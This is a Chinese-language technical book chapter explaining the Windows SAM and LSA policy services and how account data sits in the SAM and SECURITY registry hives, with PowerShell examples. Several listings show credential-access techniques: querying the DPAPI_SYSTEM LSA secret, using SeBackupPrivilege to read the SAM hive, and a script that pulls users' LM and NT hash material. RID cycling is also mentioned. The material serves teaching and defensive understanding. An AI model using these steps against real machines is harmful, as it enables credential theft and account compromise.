要连接到 SAM 服务器，安全描述符必须授予调用者 Connect 访问权限。Shutdown、Initialize 和 CreateDomain 访问权限是为 SAM 服务不再支持的操作定义的。

> 注意
>
> *默认配置仅允许计算机本地* Administrators *组成员远程访问 SAM。如果调用者不是本地管理员，无论 SAM 上的安全描述符如何配置，访问都将失败。Windows 10 引入了这一额外限制，以增加恶意用户枚举域加入系统上的本地用户和组或利用薄弱安全配置的难度。此限制不适用于域控制器或本地访问 SAM 的情况。*

##### 域对象

*域对象* 是 SAM 暴露的可安全资源。连接上的 EnumerateDomains 访问权限允许您枚举 SAM 数据库中的域名，而 LookupDomain 则允许您将这些名称转换为 SID，这是使用 SamOpenDomain API 打开域对象所必需的。

PowerShell 在 Get-SamDomain 命令中实现了此 API。在 代码清单 10-10 中，我们使用它来检查 SAM 数据库中的域配置。


```
PS> Get-SamDomain -Server $server -InfoOnly
Name     DomainId
----     --------
GRAPHITE S-1-5-21-2318445812-3516008893-216915059
Builtin  S-1-5-32

PS> $domain = Get-SamDomain -Server $server -Name "$env:COMPUTERNAME"
PS> $domain.PasswordInformation
MinimumLength : 7
HistoryLength : 24
Properties    : Complex
MaximumAge    : 42.00:00:00
MinimumAge    : 1.00:00:00
```


*代码清单 10-10：枚举并打开域*

我们首先枚举 SAM 可访问的域。由于我们使用了 InfoOnly 参数，此命令不会打开任何域对象；它只会返回名称和域 SID。我们查询的是工作站，因此第一个条目是本地工作站名称，本例中为 *GRAPHITE*，以及本地机器 SID。第二个是内置域，其中包含诸如 *BUILTIN\Administrators* 之类的组。

请注意，如果正在枚举的域位于域控制器上，SAM 服务不会查询本地 SAM 数据库。相反，该服务会从 Active Directory 访问用户数据。在这种情况下，整个域将取代本地域对象；无法直接在域控制器上查询本地用户。我们将在 第 11 章 中看到如何使用 Active Directory 的原生网络协议访问相同的信息。

我们可以使用相同的命令通过指定名称或 SID 直接打开域对象。在本例中，我们选择使用名称。由于域是一个可安全对象，您可以从以下列表中选择特定的访问权限来打开域对象：

ReadPasswordParameters  允许读取密码参数（如策略）

WritePasswordParams  允许写入密码参数

ReadOtherParameters  允许读取一般域信息

WriteOtherParameters  允许写入一般域信息

CreateUser  允许创建新用户

CreateGroup  允许创建新组

CreateAlias  允许创建新别名

GetAliasMembership  允许获取别名的成员资格

ListAccounts  允许枚举域中的用户、组或别名

Lookup  允许查找用户、组或别名的名称或 ID

AdministerServer  允许更改域配置，如域复制

拥有适当的访问权限后，您可以读取或写入域对象的属性。例如，如果您获得了 ReadPasswordParameters 访问权限，您可以使用 PasswordInformation 属性查询域的密码策略，如我们在 代码清单 10-10 中所做的那样。

如果您获得了 ListAccounts 访问权限，您还可以使用域对象枚举其他三种类型的资源：用户、组和别名。我们将在以下各节中逐一介绍这些内容。

##### 用户对象

*用户对象* 代表您所期望的内容：一个本地用户账户。您可以使用 SamOpenUser API 或 Get-SamUser PowerShell 命令打开用户对象。代码清单 10-11 展示了如何使用 Get-SamUser 命令枚举域中的用户。




```
PS> Get-SamUser -Domain $domain -InfoOnly
Name               Sid
----               ---
admin              S-1-5-21-2318445812-3516008893-216915059-1001
Administrator      S-1-5-21-2318445812-3516008893-216915059-500
DefaultAccount     S-1-5-21-2318445812-3516008893-216915059-503
Guest              S-1-5-21-2318445812-3516008893-216915059-501
user               S-1-5-21-2318445812-3516008893-216915059-1002
WDAGUtilityAccount S-1-5-21-2318445812-3516008893-216915059-504

❶ PS> $user = Get-SamUser -Domain $domain -Name "WDAGUtilityAccount"
PS> $user.UserAccountControl
❷ AccountDisabled, NormalAccount
PS> Format-NtSecurityDescriptor $user -Summary
<Owner> : BUILTIN\Administrators
<Group> : BUILTIN\Administrators
<DACL>
❸ Everyone: (Allowed)(None)(ReadGeneral|ReadPreferences|ReadLogon|ReadAccount|
ChangePassword|ListGroups|ReadGroupInformation|ReadControl)
❹ BUILTIN\Administrators: (Allowed)(None)(Full Access)
GRAPHITE\WDAGUtilityAccount: (Allowed)(None)(WritePreferences|ChangePassword|
ReadControl)
```


*代码清单 10-11：枚举域中的用户*

此处返回的用户名和 SID 列表应与 代码清单 10-1 中的输出匹配，我们在那里使用了 Get-LocalUser 命令。要获取有关用户的更多信息，您需要打开用户对象 ❶。

在打开的用户对象上，可以查询的一个属性是用户账户控制标志列表。这些标志定义了用户的各种属性。在本例中，由于我们打开了 *WDAGUtilityAccount* 用户，发现其设置了 AccountDisabled 标志 ❷。这与 代码清单 10-1 中的输出一致，该输出显示此用户账户的 Enabled 值为 False。

与连接和域类似，每个用户对象都可以配置自己的安全描述符。这些描述符可以授予以下访问权限：

ReadGeneral  允许读取常规属性；例如，用户名和全名属性

ReadPreferences  允许读取首选项；例如，用户的文本代码页首选项

WritePreferences  允许写入首选项；例如，用户的文本代码页首选项

ReadLogon  允许读取登录配置和统计信息；例如，上次登录时间

ReadAccount  允许读取账户配置；例如，用户账户控制标志

WriteAccount  允许写入账户配置；例如，用户账户控制标志

ChangePassword  允许更改用户密码

ForcePasswordChange  允许强制更改用户密码

ListGroups  允许列出用户的组成员身份

ReadGroupInformation  当前未使用

WriteGroupInformation  当前未使用

这些访问权限中最有趣的可能是 ChangePassword 和 ForcePasswordChange。前者允许通过诸如 SamChangePassword 之类的 API 更改用户密码。要成功执行此操作，调用者必须提供旧密码以及要设置的新密码。如果旧密码与当前设置的密码不匹配，服务器将拒绝更改请求。您可以在 代码清单 10-11 中看到，*Everyone* 组 ❸ 和 *WDAGUtilityAccount* 用户获得了 ChangePassword 访问权限。

然而，在某些情况下，管理员可能需要能够更改用户密码，即使他们不知道之前的密码（例如，如果用户忘记了密码）。获得用户对象上 ForcePasswordChange 访问权限的调用者可以分配新密码，而无需知道旧密码。在这种情况下，密码通过 SamSetInformationUser API 设置。在 代码清单 10-11 中，只有 *Administrators* 组获得了 ForcePasswordChange 访问权限 ❹。

##### 组对象

*组对象* 在创建用户令牌时配置其组成员身份。我们可以使用 Get-SamGroup 命令枚举域中的组，并使用 Get-SamGroupMember 枚举组的成员，如 代码清单 10-12 所示。




```
PS> Get-SamGroup -Domain $domain -InfoOnly
Name Sid
---- ---
None S-1-5-21-2318445812-3516008893-216915059-513
❶ PS> $group = Get-SamGroup $domain -Name "None"
❷ PS> Get-SamGroupMember -Group $group
RelativeId                           Attributes
----------                           ----------
       500 Mandatory, EnabledByDefault, Enabled
       501 Mandatory, EnabledByDefault, Enabled
       503 Mandatory, EnabledByDefault, Enabled
       504 Mandatory, EnabledByDefault, Enabled
      1001 Mandatory, EnabledByDefault, Enabled
      1002 Mandatory, EnabledByDefault, Enabled
```


*代码清单 10-12：列出域组对象并枚举成员*

此命令的输出可能会让您感到惊讶。我们在 代码清单 10-4 中作为 Get-LocalGroup 命令输出看到的其他组在哪里？此外，如果您检查之前的输出，您不会找到 *None* 组，尽管我们在这里看到它返回了。这是怎么回事？

首先，Get-LocalGroup 命令返回本地域和单独的 *BUILTIN* 域中的组。在 代码清单 10-12 中，我们只查看本地域，因此不会期望看到诸如 *BUILTIN\Administrators* 之类的组。

其次，`None` 组被 `Get-LocalGroup` 使用的更高层 API 隐藏了，因为它并不是一个供你正常修改的组。它由 **LSA（Local Security Authority，本地安全机构）** 管理；当创建新用户时，LSA 会自动向其中添加相应成员。

如果我们打开该组 ❶，并使用 `Get-SamGroupMember` 命令 ❷ 列出其成员，就会看到，成员存储的是用户的 **相对标识符（RID）**，以及该成员的组属性。

注意，这个组并不存储成员的完整 SID。这意味着一个组只能包含**同一域中的成员**，这极大地限制了它们的用途。这也是为什么更高层的 API 不提供简单的方法来操作这些组。

有趣的是，对于一个域对象，其默认安全描述符甚至不会授予任何主体 `CreateGroup` 访问权。该访问权用于创建新的组对象。Windows 确实不希望您使用组对象（尽管，如果您真的想，您可以以管理员身份手动更改安全描述符以允许组创建成功）。

##### 别名对象

最后一种对象类型是*别名对象*。这些对象代表了你更为熟悉的组，因为它们是`Get-LocalGroup`命令返回的底层类型。例如，*BUILTIN*域对象包含诸如*BUILTIN\Administrators*这样的组别名，该别名仅在本地Windows系统上使用。

如代码清单 10-13所示，我们可以使用`Get-SamAlias`命令枚举域中的别名，并使用`Get-SamAliasMember`查询其成员。




```
PS> Get-SamAlias -Domain $domain -InfoOnly
Name          Sid
----          ---
❶ Awesome Users S-1-5-21-1653919079-861867932-2690720175-101

❷ PS> $alias = Get-SamAlias -Domain $domain -Name "Awesome Users"
❸ PS> Get-SamAliasMember -Alias $alias
Name                     Sid
----                     ---
NT AUTHORITY\INTERACTIVE S-1-5-4
GRAPHITE\admin           S-1-5-21-2318445812-3516008893-216915059-1001
```


*代码清单 10-13：列出域别名对象并枚举成员*

在此例中，本地域中唯一的别名是*Awesome Users*❶。要查看其成员列表，我们可以按名称打开该别名❷，并使用`Get-SamAliasMember`命令❸。请注意，每个成员都存储了完整的SID，这意味着（与组不同）别名的成员可以来自不同的域。这使得别名作为分组机制更加有用，也解释了为什么Windows会尽力隐藏组对象。

组对象和别名对象支持相同的访问权限，尽管原始访问掩码值有所不同。你可以对这两种对象请求以下类型的访问权限：

AddMember  允许向对象添加新成员

RemoveMember  允许从对象中移除成员

ListMembers  允许列出对象的成员

ReadInformation  允许读取对象的属性

WriteAccount  允许写入对象的属性

至此，我们完成了对SAM远程服务的讨论。接下来，让我们快速了解一下第二个远程服务，它允许你访问域策略。

#### 域策略远程服务

微软在*MS-LSAD*中记录了用于访问LSA策略（从而访问SECURITY数据库）的协议。我们可以使用`LsaOpenPolicy` Win32 API连接到LSA策略，该API返回一个句柄供后续调用使用。PowerShell通过`Get-LsaPolicy`命令公开此API，如代码清单 10-14所示。




```
PS> $policy = Get-LsaPolicy
PS> Format-NtSecurityDescriptor $policy -Summary
<Owner> : BUILTIN\Administrators
<Group> : NT AUTHORITY\SYSTEM
<DACL>
NT AUTHORITY\ANONYMOUS LOGON: (Denied)(None)(LookupNames)
BUILTIN\Administrators: (Allowed)(None)(Full Access)
Everyone: (Allowed)(None)(ViewLocalInformation|LookupNames|ReadControl)
NT AUTHORITY\ANONYMOUS LOGON: (Allowed)(None)(ViewLocalInformation|LookupNames)
--snip--
```


*代码清单 10-14：打开LSA策略，查询其安全描述符，并查找SID*

首先，我们在本地系统上打开LSA策略。如果访问的不是本地系统，可以使用`SystemName`参数指定要访问的系统。LSA策略是一个可安全保护的对象，我们可以查询其安全描述符，如这里所示，前提是我们具有`ReadControl`访问权限。

调用`Get-LsaPolicy`命令时，可以通过`Access`参数指定以下一种或多种打开策略的访问权限：

ViewLocalInformation  允许查看策略信息

ViewAuditInformation  允许查看审计信息

GetPrivateInformation  允许查看私有信息

TrustAdmin  允许管理域信任配置

CreateAccount  允许创建新的账户对象

CreateSecret  允许创建新的机密对象

CreatePrivilege  允许创建新的特权（不支持）

SetDefaultQuotaLimits  允许设置默认配额限制（不支持）

SetAuditRequirements  允许设置审计事件配置

AuditLogAdmin  允许管理审计日志

ServerAdmin  允许管理服务器配置

LookupNames  允许查找账户的SID或名称

Notification  允许接收策略更改的通知

有了策略对象和适当的访问权限，你就可以管理服务器的配置。你还可以查找并打开SECURITY数据库中的三种对象类型，如图10-6所示：账户、机密和受信任域。以下各节将描述这些对象。

##### 账户对象

*账户对象*与我们通过SAM远程服务访问的用户对象不同。账户对象不需要与注册的用户账户关联；相反，它用于配置我们之前讨论的账户权限。例如，如果你想为某个用户账户分配特定特权，必须确保该用户的SID存在对应的账户对象，然后将该特权添加到该对象中。

如果你对策略对象具有`CreateAccount`访问权限，可以使用`LsaCreateAccount` API创建新的账户对象。但通常你不需要直接这样做。相反，你通常会从LSA策略访问账户对象，如代码清单 10-15所示。




```
❶ PS> $policy = Get-LsaPolicy -Access ViewLocalInformation
❷ PS> Get-LsaAccount -Policy $policy -InfoOnly
Name                                Sid
----                                ---
Window Manager\Window Manager Group S-1-5-90-0
NT VIRTUAL MACHINE\Virtual Machines S-1-5-83-0
NT SERVICE\ALL SERVICES             S-1-5-80-0
NT AUTHORITY\SERVICE                S-1-5-6
BUILTIN\Performance Log Users       S-1-5-32-559
--snip--

PS> $sid = Get-NtSid -KnownSid BuiltinUsers
❸ PS> $account = Get-LsaAccount -Policy $policy -Sid $sid
PS> Format-NtSecurityDescriptor -Object $account -Summary
<Owner> : BUILTIN\Administrators
<Group> : NT AUTHORITY\SYSTEM
<DACL>
❹ BUILTIN\Administrators: (Allowed)(None)(Full Access)
Everyone: (Allowed)(None)(ReadControl)
```


*代码清单 10-15：列出并打开LSA账户对象*

我们首先以 `ViewLocalInformation` 访问权限打开策略 ❶，然后使用 `Get-LsaAccount` PowerShell 命令枚举账户对象 ❷。您可以看到，输出列出了内部组，而不是我们本章前面检查的本地用户，并返回了每个组的名称和 SID。

然后，您可以通过 SID 打开账户对象；例如，这里我们打开内置用户的账户对象 ❸。账户对象是可安全保护的，并具有关联的安全描述符，您可以查询该描述符。在这种情况下，从格式化输出中可以看到，只有 *Administrators* 组对账户拥有完全访问权限 ❹。唯一的另一个 ACE 授予 *Everyone* 组 `ReadControl` 权限，这防止了账户权限被枚举。如果安全描述符允许，账户对象可以被分配以下访问权限：

View  启用查看账户对象的信息，如特权和登录权限

AdjustPrivileges  启用调整已分配的特权

AdjustQuotas  启用调整用户配额

AdjustSystemAccess  启用调整已分配的登录权限

如果我们以管理员身份重新运行 代码清单 10-15 中的命令，我们就可以使用账户对象来枚举特权和登录权限，如 代码清单 10-16 所示。




```
PS> $account.Privileges
Name                          Luid              Enabled
----                          ----              -------
SeChangeNotifyPrivilege       00000000-00000017 False
SeIncreaseWorkingSetPrivilege 00000000-00000021 False
SeShutdownPrivilege           00000000-00000013 False
SeUndockPrivilege             00000000-00000019 False
SeTimeZonePrivilege           00000000-00000022 False

PS> $account.SystemAccess
InteractiveLogon, NetworkLogon
```


*代码清单 10-16：枚举特权和登录权限*

这里有趣的是，特权和登录权限以不同的方式列出，尽管您之前看到账户权限以类似于特权的方式表示：使用名称来标识要分配的权利。对于账户对象，特权存储为 LUID 列表，这与 Token 对象使用的格式相同。然而，登录权限存储在 `SystemAccess` 属性中的一组位标志中。

这种差异是由于 Microsoft 设计账户权限 API 的方式所致，这些 API 被 `Get-NtAccountRight` 及相关命令使用。这些 API 将各种账户权限和特权合并为一个，使开发人员更容易编写正确的代码。我建议使用 `Get-NtAccountRight` 或底层 API，而不是直接访问 LSA 策略来检查和修改账户权限。

##### 秘密对象

LSA 可以为系统上的其他服务以及自身维护秘密数据。它通过 *秘密对象* 公开这些数据。要创建新的秘密对象，您需要对策略拥有 `CreateSecret` 访问权限。代码清单 10-17 展示了如何打开和检查现有的 LSA 秘密对象。请以管理员身份运行这些命令。




```
PS> $policy = Get-LsaPolicy
❶ PS> $secret = Get-LsaSecret -Policy $policy -Name "DPAPI_SYSTEM"
❷ PS> Format-NtSecurityDescriptor $secret -Summary
<Owner> : BUILTIN\Administrators
<Group> : NT AUTHORITY\SYSTEM
<DACL>
BUILTIN\Administrators: (Allowed)(None)(Full Access)
Everyone: (Allowed)(None)(ReadControl)

❸ PS> $value = $secret.Query()
PS> $value
CurrentValue    CurrentValueSetTime  OldValue        OldValueSetTime
------------    -------------------  --------        ---------------
{1, 0, 0, 0...} 3/12/2021 1:46:08 PM {1, 0, 0, 0...} 11/18 11:42:47 PM

❹ PS> $value.CurrentValue | Out-HexDump -ShowAll
          00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F  - 0123456789ABCDEF
-----------------------------------------------------------------------------
00000000: 01 00 00 00 3B 14 CB FB B0 83 3D DF 98 A5 42 F9  - ....;.....=...B.
00000010: 65 64 4B B5 95 63 E1 E8 9C C8 00 C0 80 0C 71 E0  - edK..c........q.
00000020: C3 46 B1 43 A4 96 0E 65 5E B1 EC 46              - .F.C...e^..F
```


*代码清单 10-17：打开和检查 LSA 秘密*

我们首先打开策略，然后使用 `Get-LsaSecret` 命令按名称打开一个秘密 ❶。没有 API 可以枚举存储的秘密；您必须知道它们的名称才能打开它们。在这种情况下，我们打开一个应该存在于每个系统上的秘密：*数据保护 API (DPAPI)* 主密钥，名为 *DPAPI_SYSTEM*。DPAPI 用于基于用户密码加密数据。为了使其正常工作，它需要一个系统主密钥。

由于秘密是可安全保护的，我们可以检查其安全描述符 ❷，它可以分配以下访问权限：

SetValue  启用设置秘密的值

QueryValue  启用查询秘密的值

如果您拥有 `QueryValue` 访问权限，您可以使用 `Query` 方法检查密钥的内容，如我们在 代码清单 10-17 中所做的 ❸。秘密包含当前值和先前值，以及这些值设置的时间戳。在这里，我们以十六进制显示当前值 ❹。秘密值的内容由 DPAPI 定义，我们不会在本书中进一步深入探讨。

##### 受信任域对象

最后一种策略对象是受信任域对象（Trusted Domain Object，TDO）。它表达本域与其他域或适用 Kerberos Realm 之间的信任信息，并不限于同一林内的关系。原书从 LSA 远程策略接口介绍这类对象；在 AD DS 中，相应信任数据以 trustedDomain 目录对象表示，LSA 接口与目录属性具有对应的数据模型。

代码清单 10-18 展示了如何在域控制器上打开策略，然后查询受信任域列表的示例。




```
PS> $policy = Get-LsaPolicy -ServerName "PRIMARYDC"
PS> Get-LsaTrustedDomain -Policy $policy -InfoOnly
Name                      TrustDirection TrustType
----                      -------------- ---------
engineering.mineral.local BiDirectional  Uplevel
sales.mineral.local       BiDirectional  Uplevel
```


*代码清单 10-18：枚举域控制器的信任关系*

在现代 AD DS 中，可以通过 AD 管理工具检查信任关系，也可以根据具体接口的用途读取受信任域信息。下面的补充内容说明目录对象与 LSA 信任模型的对应关系；第 11 章还将通过 AD PowerShell 模块查看信任配置。

> 注意
>
> *尽管受信任域是可安全保护的对象，但其安全描述符无法通过任何远程服务API进行配置；尝试这样做将产生错误。这是因为安全性由Active Directory实现，而非LSA。*

###### 补充原理：Trusted Domain Object 与信任密钥

TDO 是域命名上下文中的目录对象，通常位于 CN=System 容器下。假设资源域 resource.example.test 与账户域 accounts.example.test 建立单向信任，资源域上的 TDO 记录对账户域的信任配置，账户域也具有对应的信任状态。域间信任不是一个跨两个目录数据库共享的单一对象；两侧状态各自存储、管理和复制。

| 属性 | 主要含义 |
| --- | --- |
| trustPartner、flatName | 对端的 DNS 名称及适用的平面名称 |
| securityIdentifier | 适用 Windows 域对端的 SID |
| trustDirection | 从当前域观察的信任方向 |
| trustType | 对端的信任类型，例如基于 AD 的 Windows 域或非 Windows Kerberos Realm |
| trustAttributes | 传递性、林内或林间范围、隔离及其他信任行为标志 |
| msDS-TrustForestTrustInfo | 林信任涉及的名称后缀、域名称及域 SID 等信息 |
| msDS-SupportedEncryptionTypes | 适用信任的加密类型信息 |
| trustAuthIncoming、trustAuthOutgoing | 方向相关的受保护信任认证材料 |

MS-ADTS 的 trustDirection 采用位标志表示方向：

| 当前域 TDO 的值 | 含义 |
| --- | --- |
| 0 | 禁用该信任 |
| 1（Inbound） | 对端信任当前域 |
| 2（Outbound） | 当前域信任对端 |
| 3（Bidirectional） | 双方互相信任 |

因此在前面的单向例子中，资源域的 TDO 方向为 2，账户域的对应方向为 1。双向信任包含两个方向，不意味着必须使用同一份长期认证材料。两端 TDO 中与同一方向对应的信任认证信息使相应认证机构能够建立可验证的跨域凭据关系。

应区分信任认证材料、由其导出或管理的协议密钥以及一次 Kerberos 交换产生的会话密钥。信任密钥用于相应的域间票据保护等认证机制，不是域用户密码、计算机账户密码或任意服务的长期密钥。Netlogon 还承担适用的信任维护和验证职责。信任认证材料具有受保护的秘密属性语义，普通 LDAP 查询不能读取它们；了解 TDO 的字段不等于可以访问这些秘密。

trustAttributes 与 trustDirection 也是不同概念。例如 NON_TRANSITIVE 约束传递性，WITHIN_FOREST 表示林内关系，FOREST_TRANSITIVE 表示相应林信任，QUARANTINED_DOMAIN 和 CROSS_ORGANIZATION 则与不同的安全边界处理规则有关。信任状态的管理显示通常由这些信息共同解释，而不是由单个整数决定所有行为。实际支持的标志和密钥类型取决于信任类型、系统版本及安全配置。

参考：[MS-ADTS：Essential Attributes of a Trusted Domain Object](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c9efe39c-f5f9-43e9-9479-941c20d0e590)、[trustAuthInfo Attributes](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c964fca9-c50e-426a-9173-5bf3cb720e2e)、[trustDirection](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/5026a939-44ba-47b2-99cf-386a9e674b04)、[MS-LSAD：Trusted Domain Object Data Model](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-lsad/0228f75e-9725-479c-b4cd-1cacd667343c)。

##### 名称查找与映射

如果你获得LookupNames访问权限，域策略远程服务将允许你将SID转换为名称，反之亦然。例如，如代码清单 10-19所示，你可以使用`Get-LsaName` PowerShell命令指定一个或多个SID，以接收相应的用户和域。你也可以指定一个名称，并使用`Get-LsaSid`接收SID。




```
PS> $policy = Get-LsaPolicy -Access LookupNames
PS> Get-LsaName -Policy $policy -Sid "S-1-1-0", "S-1-5-32-544"
Domain  Name           Source  NameUse
------  ----           ------  -------
        Everyone       Account WellKnownGroup
BUILTIN Administrators Account Alias

PS> Get-LsaSid -Policy $policy -Name "Guest" | Select-Object Sddl
Sddl
----
S-1-5-21-1653919079-861867932-2690720175-501
```


*代码清单 10-19：从策略中查找SID或名称*

在Windows 10之前，未认证用户可以使用查找API枚举系统上的用户，因为匿名用户获得了LookupNames访问权限。这是一个问题，因为攻击者可以通过*RID循环*暴力破解系统上的有效用户。如你在代码清单 10-14中所见，当前版本的Windows明确拒绝了LookupNames访问权限。然而，对于已认证的非管理员域用户，RID循环仍然是一种有用的技术，因为非管理员无法使用SAM远程服务。

还可以添加从SID到名称的映射，即使它们不是众所周知的SID或SAM数据库中的注册账户。Win32 API `LsaManageSidNameMapping`控制此功能。它被SCM（在第3章中讨论）用于设置服务特定的SID以控制资源访问，你也可以自己使用它，但会遇到以下限制：

- 调用者需要启用SeTcbPrivilege特权，并且必须与LSA位于同一系统上。
- 要映射的SID必须位于NT安全机构中。
- SID的第一个RID必须在80到111之间（包括这些值）。
- 必须先注册域SID，然后才能在该域中添加子SID。

你可以调用`LsaManageSidNameMapping` API，使用`Add-NtSidName`和`Remove-NtSidName` PowerShell命令添加或删除映射。代码清单 10-20展示了如何以管理员身份向LSA添加SID到名称的映射。




```
❶ PS> $domain_sid = Get-NtSid -SecurityAuthority Nt -RelativeIdentifier 99
❷ PS> $user_sid = Get-NtSid -BaseSid $domain_sid -RelativeIdentifier 1000
PS> $domain = "CUSTOMDOMAIN"
PS> $user = "USER"
PS> Invoke-NtToken -System {
  ❸ Add-NtSidName -Domain $domain -Sid $domain_sid -Register
    Add-NtSidName -Domain $domain -Name $user -Sid $user_sid -Register
  ❹ Use-NtObject($policy = Get-LsaPolicy) {
        Get-LsaName -Policy $policy -Sid $domain_sid, $user_sid
    }
  ❺ Remove-NtSidname -Sid $user_sid -Unregister
    Remove-NtSidName -Sid $domain_sid -Unregister
}
Domain       Name      Source  NameUse
------       ----      ------  -------
CUSTOMDOMAIN           Account Domain
CUSTOMDOMAIN USER      Account WellKnownGroup
```


*代码清单 10-20：添加和删除SID到名称的映射*

我们首先定义RID为99的域SID ❶，然后基于该域SID创建RID为1000的用户SID ❷。我们正在模拟*SYSTEM*用户，因此我们拥有SeTcbPrivilege特权，这意味着我们可以使用带有Register参数的`Add-NtSidName`命令来添加映射❸。（回想一下，你需要先注册域，然后再添加用户。）然后我们使用策略检查LSA的SID映射❹。最后，我们删除SID到名称的映射以清理我们所做的更改❺。

这结束了我们对LSA策略的讨论。现在让我们看看两个配置数据库SAM和SECURITY是如何在本地存储的。

### SAM 和 SECURITY 数据库

SAM 和 SECURITY 都以注册表配置单元的形式保存在本机，但它们承担不同职责。理解两者的分工，比记忆某个注册表偏移量更重要：

| 配置单元 | 主要内容 | 典型用途 |
| --- | --- | --- |
| `SYSTEM` | 系统启动配置及派生启动密钥所需的材料 | 参与保护 SAM 和 SECURITY 中的敏感数据 |
| `SAM` | 本地用户和组、账户属性、受保护的密码验证材料及部分附加凭据 | 本地账户身份验证与组管理 |
| `SECURITY` | LSA Secrets、缓存域登录验证器、本地安全策略相关数据 | 服务凭据、计算机账户秘密、离线域登录等 |

直接检查这些配置单元可以帮助理解账户数据在本机如何持久化，也可能暴露远程管理接口未直接返回的内部结构。**这不表示普通用户可以直接读取 SAM 或 SECURITY**：它们受到专门的访问控制保护，正常情况下需要适当的备份权限、SYSTEM 上下文或其他受控的管理路径。

警告

*这些注册表项并非设计为可直接访问，因此它们存储用户和策略配置的方式可能随时更改。请记住，本节提供的描述在你阅读时可能已不再准确。此外，由于直接访问是恶意软件常用的技术，你尝试运行的本节脚本代码很可能会被系统上运行的任何防病毒产品阻止。*

![SYSTEM、SAM 与 SECURITY 配置单元的关系](./image/diagrams/sam-security-secret-storage.svg)

*补充示意图：SYSTEM 中的启动密钥材料参与保护 SAM 的 PEK 与 SECURITY 中的 LSA Secrets；SAM 与 SECURITY 存储不同类别的账户及安全数据。*

#### 通过注册表访问 SAM 数据库

让我们从 SAM 数据库开始，它位于注册表中的 *REGISTRY\MACHINE\SAM*。该数据库受到保护，只有 *SYSTEM* 用户才能读写其注册表项。你可以使用 Start-Win32ChildProcess 命令以 *SYSTEM* 用户身份运行 PowerShell，然后通过这种方式访问注册表，但有一种更简单的方法。

作为管理员，我们可以通过启用 SeBackupPrivilege 来绕过注册表上的读取访问检查。如果我们在启用此特权时创建一个新的对象管理器驱动器提供程序，就可以使用 shell 检查 SAM 数据库注册表项。以管理员身份运行 代码清单 10-21 中的命令。




```
PS> Enable-NtTokenPrivilege SeBackupPrivilege
PS> New-PSDrive -PSProvider NtObjectManager -Name SEC -Root ntkey:MACHINE
PS> ls -Depth 1 -Recurse SEC:\SAM\SAM
Name                    TypeName
----                    --------
SAM\SAM\Domains         Key
SAM\SAM\LastSkuUpgrade  Key
SAM\SAM\RXACT           Key
❶ SAM\SAM\Domains\Account Key
❷ SAM\SAM\Domains\Builtin Key
```


*代码清单 10-21：使用 SeBackupPrivilege 映射* MACHINE *注册表项并列出 SAM 数据库注册表项*

我们首先启用 SeBackupPrivilege。启用该特权后，我们可以使用 New-PSDrive 命令将 *MACHINE* 注册表项的视图映射到 *SEC:* 驱动器。这使驱动器能够利用 SeBackupPrivilege 绕过安全检查。

我们可以使用正常的 PowerShell 命令列出 SAM 数据库注册表项的内容。两个最重要的项是 *Account* ❶ 和 *Builtin* ❷。*Account* 项代表我们通过 SAM 远程服务访问的本地域，并包含本地用户和组的详细信息。*Builtin* 项包含本地内置组；例如，*BUILTIN\Administrators*。

##### 提取用户配置

让我们利用对 SAM 数据库注册表项的访问权限来提取用户帐户的配置。代码清单 10-22 展示了如何检查用户的配置。以管理员身份运行这些命令。




```
PS> $key = Get-Item SEC:\SAM\SAM\Domains\Account\Users\000001F4 ❶
PS> $key.Values ❷
Name                    Type   DataObject
----                    ----   ----------
F                       Binary {3, 0, 1, 0...}
V                       Binary {0, 0, 0, 0...}
SupplementalCredentials Binary {0, 0, 0, 0...}

PS> function Get-VariableAttribute($key, [int]$Index) {
    $MaxAttr = 0x11
    $V = $key["V"].Data
    $base_ofs = $Index * 12
    $curr_ofs = [System.BitConverter]::ToInt32($V, $base_ofs) + ($MaxAttr * 12)
    $len = [System.BitConverter]::ToInt32($V, $base_ofs + 4)

    if ($len -gt 0) {
       $V[$curr_ofs..($curr_ofs+$len-1)]
    } else {
        @()
    }
}

PS> $sd = Get-VariableAttribute $key -Index 0 ❸
PS> New-NtSecurityDescriptor -Byte $sd
Owner                  DACL ACE Count SACL ACE Count Integrity Level
-----                  -------------- -------------- ---------------
BUILTIN\Administrators 4              2              NONE

PS> Get-VariableAttribute $key -Index 1 | Out-HexDump -ShowAll ❹
                   00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F  - 0123456789ABCDEF
-----------------------------------------------------------------------------
00000000: 41 00 64 00 6D 00 69 00 6E 00 69 00 73 00 74 00  - A.d.m.i.n.i.s.t.
00000010: 72 00 61 00 74 00 6F 00 72 00                    - r.a.t.o.r.

PS> $lm = Get-VariableAttribute $key -Index 13 ❺
PS> $lm | Out-HexDump -ShowAddress
00000000: 03 00 02 00 00 00 00 00 4B 70 1B 49 1A A4 F9 36
00000010: 81 F7 4D 52 8A 1B A5 D0

PS> $nt = Get-VariableAttribute $key -Index 14 ❻
PS> $nt | Out-HexDump -ShowAddress
00000000: 03 00 02 00 10 00 00 00 CA 15 AB DA 31 00 2A 72
00000010: 6E 4B CE 89 27 7E A6 F6 D8 19 CE B7 58 AC 93 F5
00000020: D1 89 73 FB B2 C3 AA 41 95 FE 6F F8 B7 58 37 09
00000030: 0D 4B E2 4C DB 37 3F 91
```


*代码清单 10-22：显示默认管理员用户的数据*

注册表项将用户信息存储在键中，键名是用户在域中 RID 的十六进制表示。例如，在 代码清单 10-22 中，我们查询 *Administrator* 用户，该用户的 RID 始终为十进制的 500。因此，我们知道它将存储在键 000001F4 中，即 RID 的十六进制形式 ❶。你也可以列出 *Users* 键以查找其他用户。

该键包含少量二进制值 ❷。在此示例中，我们有三个值：F 值，即用户的一组固定大小属性；V 值，即一组可变大小属性；以及 SupplementalCredentials，用于保存附加的凭据材料。它可能包含 WDigest 等身份验证包数据；某些账户数据库格式中还会保存 Kerberos 相关密钥材料。具体内容取决于账户类型、Windows 版本和已启用的身份验证组件。它不是用来存储生物特征模板的通用容器，也不应被理解为明文密码字段。

在可变大小属性值的开头是一个属性索引表。每个索引条目都有偏移量、大小和附加标志。重要的用户数据存储在这些索引中：

**索引 0**    用户对象的安全描述符 ❸

**索引 1**    用户名 ❹

**索引 13**    用户的 LM 哈希 ❺

**索引 14**    用户的 NT 哈希 ❻

